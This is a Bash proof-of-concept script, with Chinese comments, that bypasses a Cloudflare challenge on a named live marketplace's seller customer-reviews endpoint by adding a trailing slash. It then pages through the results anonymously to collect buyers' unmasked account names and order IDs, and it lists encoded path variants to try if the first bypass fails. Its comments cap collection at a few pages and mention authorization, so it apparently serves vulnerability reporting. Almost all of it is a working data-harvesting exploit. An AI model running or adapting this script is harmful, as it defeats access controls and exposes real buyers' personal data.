#!/usr/bin/env bash
# ==============================================================================
# KALEOZ 类卖家中心：/seller/statistics/customer-reviews 未认证批量拉买家身份
#   漏洞点：CF Managed Challenge 按「字面路径」精确匹配，尾斜杠即可绕过
#   影响：匿名分页读取 买家账号名(name) + 订单号(order_id) + 商品/评价原文
# 用法：bash kaleoz_seller_customer_reviews_unauth_bulk.sh <seller_id> [max_pages] [outdir]
# 例：  bash kaleoz_seller_customer_reviews_unauth_bulk.sh 2064657 3 ./out
# 依赖：curl、python3
# ==============================================================================
set -u

HOST="${HOST:-https://www.kaleoz.com}"
SID="${1:?need seller_id}"
MAXP="${2:-2}"
OUT="${3:-./out}"
API="/seller/statistics/customer-reviews"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"

# ---- 通道铁律 ----------------------------------------------------------------
# 本机有系统代理/TUN 时不要盲目不加参数；同时必须选「站点放行地域」的出口。
# 直连被地域门挡住会返回 ~4KB Access denied，那不是 WAF 结论，别当阴性。
# 需要直连源站/边缘时显式 --noproxy '*'；走记录代理时按平台给的方式配。
CURL=(curl -sS --http2 -H "User-Agent: $UA" -H 'Accept: application/json')
# CURL=(curl -sS --http2 --noproxy '*' -H "User-Agent: $UA" -H 'Accept: application/json')

mkdir -p "$OUT"

probe () { # $1=path+query  $2=tag
  local url="$HOST$1" tag="$2"
  # -D 头单独存，便于看 cf-mitigated / content-type
  "${CURL[@]}" -D "$OUT/$tag.hdr" -o "$OUT/$tag.bin" -w '%{http_code} %{size_download} %{content_type}\n' "$url"
}

echo "== 1) 基线：不带尾斜杠，应被 CF Managed Challenge 拦下（403 + cf-mitigated: challenge）"
probe "$API?seller_id=$SID&limit=12&offset=0&reviews_code=all" "base"
grep -iE '^(HTTP/|cf-mitigated|content-type|server)' "$OUT/base.hdr" || true

echo
echo "== 2) 绕过：仅加一个尾斜杠，零 Cookie 取 JSON"
probe "$API/?seller_id=$SID&limit=50&offset=0&reviews_code=all" "bypass"
grep -iE '^(HTTP/|content-type|cf-mitigated)' "$OUT/bypass.hdr" || true

if ! grep -qi 'application/json' "$OUT/bypass.hdr"; then
  echo "[!] 尾斜杠未拿到 JSON，按序试编码变体（都需 --path-as-is）"
  for v in "$API%2f?..." "$API//?..." ; do :; done
  # 具体：/seller/statistics/customer-reviews%2f、//seller/...customer-reviews、
  #       /seller/statistics/customer-reviews/.、.../customer-reviews;/
  # curl 加 --path-as-is 后逐个替换 $API 试，命中判据同样是 200 + application/json。
  exit 1
fi

echo
echo "== 3) 解析总量与样本"
python3 - "$OUT/bypass.bin" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
data=d.get("data",d)
pg=data.get("paging",{})
rows=data.get("review_content",[]) or data.get("items",[])
print("paging:",pg)
print("items:",len(rows))
names={r.get("name") for r in rows if r.get("name")}
oids={r.get("order_id") for r in rows if r.get("order_id")}
print("distinct name:",len(names),"distinct order_id:",len(oids))
if rows:
    r=rows[0]
    print("sample keys:",sorted(r.keys()))
    print("sample: order_id=%s name=<%s> masked(current_user_name)=<%s>"%(
        r.get("order_id"), r.get("name"), r.get("current_user_name")))
    # 判据核心：name 未脱敏、current_user_name 已脱敏 → 脱敏被同响应原始字段旁路
PY

echo
echo "== 4) 有限翻页（默认 $MAXP 页，limit=50），不做全量拖库"
off=0
for i in $(seq 1 "$MAXP"); do
  probe "$API/?seller_id=$SID&limit=50&offset=$off&reviews_code=all" "page_$i"
  python3 - "$OUT/page_$i.bin" <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1]))
except Exception as e:
    print("parse-fail",e); raise SystemExit
data=d.get("data",d); rows=data.get("review_content",[]) or data.get("items",[])
pg=data.get("paging",{})
print("page items=%s total=%s current=%s pages=%s"%(
    len(rows),pg.get("total"),pg.get("current"),pg.get("pages")))
PY
  off=$((off+50))
done

echo
echo "[i] 取证只保留前 $MAXP 页；定性依据是 paging.total 与样本字段一致性，"
echo "    无授权时不要继续全量枚举/外传数据。"
